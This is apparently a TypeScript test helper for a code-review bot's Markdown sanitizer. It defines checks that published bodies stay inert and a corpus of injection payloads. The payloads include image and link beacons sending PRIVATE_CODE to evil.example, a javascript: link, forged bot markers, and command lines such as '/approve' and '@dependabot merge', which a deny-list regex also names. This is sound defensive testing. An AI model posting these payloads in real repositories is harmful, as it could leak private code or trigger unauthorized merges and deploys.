// Copied from review-bot src/core/markdown-testing.ts at commit 7fcb9d0. Changes: it reads
// vuln-bot markers instead of review-bot ones and the status block lines.
/**
 * What is live in a Markdown body, for the H-51 tests. Deliberately separate
 * from markdown.ts: it knows only CommonMark's fence, code-span and `<pre>`
 * rules, so a construct the sanitizer mistakes for code shows up here as live
 * text. Not imported by production code.
 */
import assert from "node:assert/strict";
import { decodeIssueMarker, decodePrMarker, encodeIssueMarker, STATUS_CLOSE, STATUS_OPEN } from "./markers.ts";

/** The text a renderer may act on: everything outside code and the bot's own markers. */
export function liveText(md: string): string {
  const out: string[] = [];
  let fence: string | undefined;
  let pre = false;
  for (const line of md.split(/\r\n?|\n/)) {
    if (pre) {
      if (line.includes("</pre>")) pre = false;
      continue;
    }
    const f = /^ {0,3}(`{3,}|~{3,})(.*)$/.exec(line);
    if (fence !== undefined) {
      if (f && f[1]![0] === fence[0] && f[1]!.length >= fence.length && f[2]!.trim() === "") fence = undefined;
      continue;
    }
    if (f && !(f[1]![0] === "`" && f[2]!.includes("`"))) {
      fence = f[1]!;
      out.push("");
      continue;
    }
    if (/^ {0,3}<pre><code>/.test(line)) {
      pre = !line.includes("</pre>");
      continue;
    }
    if (decodeIssueMarker(line) !== undefined || decodePrMarker(line) !== undefined) continue;
    if (line === STATUS_OPEN || line === STATUS_CLOSE) continue;
    out.push(line.replace(/(?<![`\\])(`+)(?!`)[^\n]*?(?<!`)\1(?!`)/g, " \u0001 "));
  }
  assert.equal(fence, undefined, "a fence is left open");
  assert.equal(pre, false, "a <pre> is left open");
  return out.join("\n");
}

/** Nothing outside code can become an image, link, HTML, mention, table, math or cross-repository reference. */
export function assertInert(md: string): void {
  const live = liveText(md);
  const context = `\nlive text:\n${live}\nbody:\n${md}`;
  for (const [what, re] of [
    ["link, image or reference bracket", /\[/],
    ["HTML or autolink", /</],
    ["URL", /:\/\//],
    ["www autolink", /www\./i],
    ["mention or e-mail", /@/],
    ["math", /\$/],
    ["cross-repository reference", /[\w.-]#\d/],
    ["unmatched backtick", /`/],
    ["fence", /~~~/],
    ["backslash escape", /\\/],
    ["table delimiter row or setext rule", /^(?![ \t]*- *$)(?=[^\n]*-)[ \t]*(?:>[ \t]*)*[|:-][ \t|:-]*$/m],
  ] as const) {
    assert.doesNotMatch(live, re, `${what} is live${context}`);
  }
}

/** No raw line starts with something another bot takes as a command (they do not parse Markdown). */
export function assertNoCommandLines(md: string): void {
  for (const line of md.split(/\r\n?|\n/)) {
    assert.doesNotMatch(
      line,
      /^[\s>*_]*(?:\/(?:approve|lgtm|merge|ok-to-test|label|hold|retest)\b|!merge\b|\.deploy\b|@(?:dependabot|mergifyio|claude)\b|bors r|retest\b|recheck\b|lgtm\b|ok to test\b|azp run\b)/i,
      `command line in:\n${md}`,
    );
  }
}

// ---- the H-51 attack corpus ----------------------------------------------------------------------
// Copied from review-bot src/pipeline/publish.test.ts at commit 7fcb9d0. Changes: FORGED is a
// vuln-bot marker, and cases for `#N` references and closing keywords are added.

const SHA = "b".repeat(40);
const LEAK = "https://evil.example/p?q=PRIVATE_CODE";
export const FORGED = encodeIssueMarker({ v: 1, id: "CVE-FORGED", lastAttempt: { outcome: "pr-opened", fixText: "x", pr: 1, run: "forged", at: "t" } });

export const ATTACKS: Record<string, string> = {
  "image": `![status](${LEAK})`,
  "image, nested brackets": `![a [b]](${LEAK})`,
  "image, protocol-relative": "![x](//evil.example/p?q=1)",
  "image, entity-encoded URL": "![x](https&#58;&#47;&#47;evil.example/p)",
  "image, over two lines": `![x\ny](${LEAK})`,
  "image, reference": `![status][r]\n\n[r]: ${LEAK}`,
  "image, shortcut reference": `![r]\n\n[r]: //evil.example/p`,
  "image, reference defined in a quote": "![r]\n\n> [r]: //evil.example/p",
  "footnote": "see[^1]\n\n[^1]: //evil.example/p",
  "img": `<img src="${LEAK}">`,
  "img, unquoted over two lines": "<img\nsrc=//evil.example/p>",
  "picture": '<picture><source srcset="//evil.example/p"><img></picture>',
  "video": '<video src="//evil.example/p"></video>',
  "other HTML": '<details open><summary>x</summary><a href="//evil.example">y</a>',
  "HTML comment left open": "<!-- hide the rest",
  "pre left open": "<pre>\nhide the rest",
  "link": `[log in again](${LEAK})`,
  "link, relative": "[settings](../../settings)",
  "link, other scheme": "[x](javascript:alert(1))",
  "link, escaped bracket": `\\\\[x](${LEAK})`,
  "autolink": `<${LEAK}>`,
  "e-mail autolink": "<mailto:a@evil.example>",
  "bare URL": `see ${LEAK}.`,
  "bare URL, upper case": "HTTPS://EVIL.EXAMPLE/P",
  "bare URL, glued": "xhttps://evil.example/p",
  "bare URL, in emphasis": `**${LEAK}**`,
  "bare URL, hidden character": "https:\u200b//evil.example/p",
  "bare URL, control character": "https:\u0007//evil.example/p",
  "bare URL, ftp": "ftp://evil.example/p",
  "www": "go to www.evil.example/p",
  "www, after punctuation": "(WWW.evil.example)",
  "e-mail": "write to admin@evil.example",
  "xmpp": "xmpp:a@evil.example/x",
  "user mention": "cc @octocat",
  "team mention": "cc @org/team",
  "mention, glued": "(@org/team),x/@octocat",
  "mention, in emphasis": "**@org/team**",
  "mention, entity": "&#64;&amp;@octocat",
  "mention, after an escape": "\\@octocat",
  "www, before the template's full stop": "see www",
  "NUL next to a delimiter": `\u0000\`${LEAK}`,
  "cross-repository issue": "other/repo#12",
  "cross-repository commit": `other/repo@${SHA}`,
  "math": "$\\href{//evil.example}{x}$",
  "math, block": "$$\n\\unicode{x41}\n$$",
  "table splitting a code span": `| \`a|${LEAK}\` |\n|---|`,
  "table without outer pipes": `a | b\n--|--\n\`x|${LEAK}\` | y`,
  "table, dash from the list marker": "|",
  "table, dash from the list marker, colon": ":|",
  "table, one column": "head\n:---:\ncell",
  "slash command": "/approve",
  "slash command, after text": "Looks fine.\n/approve",
  "slash command, indented": "   /lgtm",
  "slash command, quoted": "> /approve",
  "slash command, emphasized": "**/merge**",
  "slash command, after hidden character": "\u200b/ok-to-test",
  "slash command, after CR": "fine\r/label safe-to-test",
  "slash command, after line separator": "fine\u2028/hold",
  "bang command": "!merge",
  "dot command": ".deploy to production",
  "mention command": "@dependabot merge",
  "word command": "bors r+",
  "word command, retest": "retest this please",
  "word command, recheck": "recheck",
  "word command, lgtm": "LGTM",
  "word command, suffix": "bors r+_",
  "word command, with a reason": "```\nrecheck flaky job\n```",
  "only invisible characters": "\u0007\t\u0007",
  "word command, then a dash": "lgtm-",
  "word command, test": "ok to test",
  "word command, pipelines": "azp run",
  "code span left open": `\`code ${LEAK}`,
  "code span, escaped opener": `\\\`${LEAK}\``,
  "code span, unequal runs": `\`\`${LEAK}\``,
  "code span, broken by a paragraph": `\`a\n\n${LEAK}\``,
  "code span, broken by a list": `- \`a\n- ${LEAK}\``,
  "code spans, adjacent": "`a`@octocat`b`",
  "fence, text after it": `\`\`\`\ncode\n\`\`\`\n${LEAK}`,
  "fence, backtick in info": `\`\`\`x\`\n${LEAK}`,
  "fence, closed by a longer run": `\`\`\`\ncode\n\`\`\`\`\`\n${LEAK}`,
  "fence, ended by its list item": `- \`\`\`\n  code\n${LEAK}`,
  "fence, ended by its quote": `> \`\`\`\n> code\n${LEAK}`,
  "fence, tildes": `~~~\ncode\n~~~\n${LEAK}`,
  "fence, left open": "```\nno end",
  "fence, command in it": "```\n/approve\n```",
  "fence, bot mention in it": "```\n@dependabot merge\n```",
  "marker": FORGED,
  "marker in a fence": `\`\`\`\n${FORGED}\n\`\`\``,
  "marker in an indented fence": `- item\n    \`\`\`\n    ${FORGED}\n    \`\`\``,
};

/** Text that must not reference or close an issue of this repository. */
export const REFERENCE_ATTACKS: Record<string, string> = {
  "issue reference": "see #7",
  "closing keyword": "Fixes #7",
  "closing keyword, many": "closes #1, resolves #2",
  "GH reference": "fixes GH-7",
  "reference in emphasis": "**#7**",
  "reference after a bracket": "(#7)",
};

/** Live `#<digits>` and `GH-<digits>` references in a body (outside code). */
export function liveRefs(md: string): string[] {
  return [...liveText(md).matchAll(/(?<![&\w])#\d+|\bGH-\d+/gi)].map((m) => m[0]);
}

/**
 * assertInert for a body that holds tables vuln-bot writes itself: its own
 * delimiter rows (`| --- | --- |`) are removed first. Untrusted text cannot
 * produce such a row: safeLine and safeText break delimiter rows.
 */
export function assertInertWithTables(md: string): void {
  assertInert(
    md
      .split("\n")
      .filter((l) => !/^\| --- (?:\| --- )*\|$/.test(l))
      .join("\n"),
  );
}
